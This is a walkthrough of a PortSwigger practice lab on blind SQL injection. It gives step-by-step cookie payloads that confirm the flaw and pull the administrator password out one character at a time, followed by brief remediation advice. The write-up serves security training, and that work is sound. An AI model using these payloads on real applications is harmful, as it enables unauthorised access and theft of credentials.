# Lab: Blind SQL Injection with Conditional Responses

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [Blind SQL injection with conditional responses](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses)

## Overview

The `TrackingId` cookie is vulnerable to blind SQL injection. The application returns a "Welcome back!" message when the query returns rows and nothing when it doesn't. By crafting boolean conditions that test each character of the administrator's password, the full password can be extracted one character at a time.

## Key Concepts

- **Blind SQL injection:** No data is returned in the response — the only signal is a change in application behaviour (presence/absence of a string).
- **Conditional boolean inference:** `AND (condition)` causes the query to return rows (true) or no rows (false), changing the response.
- **Character-by-character extraction:** Use `SUBSTRING(password,N,1)='x'` to test each character position, narrowing down with binary search.

## Attack Flow

### Step 1 — Confirm injection point

Append to the TrackingId cookie:
```
' AND 1=1--   ← "Welcome back!" present
' AND 1=2--   ← "Welcome back!" absent
```

### Step 2 — Confirm target table

```
' AND (SELECT 'x' FROM users LIMIT 1)='x'--
```
"Welcome back!" → `users` table exists.

### Step 3 — Confirm administrator exists

```
' AND (SELECT 'x' FROM users WHERE username='administrator')='x'--
```

### Step 4 — Determine password length

```
' AND (SELECT 'x' FROM users WHERE username='administrator' AND LENGTH(password)>N)='x'--
```
Binary search until length is found (typically 20).

### Step 5 — Extract each character

```
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'--
```
Iterate through positions 1–20, testing each character against `a-z0-9`.

### Step 6 — Log in as administrator

Use the assembled password — lab solved.

## Remediation

- Use parameterised queries.
- Avoid returning different responses for authenticated vs unauthenticated states that can be used for inference.
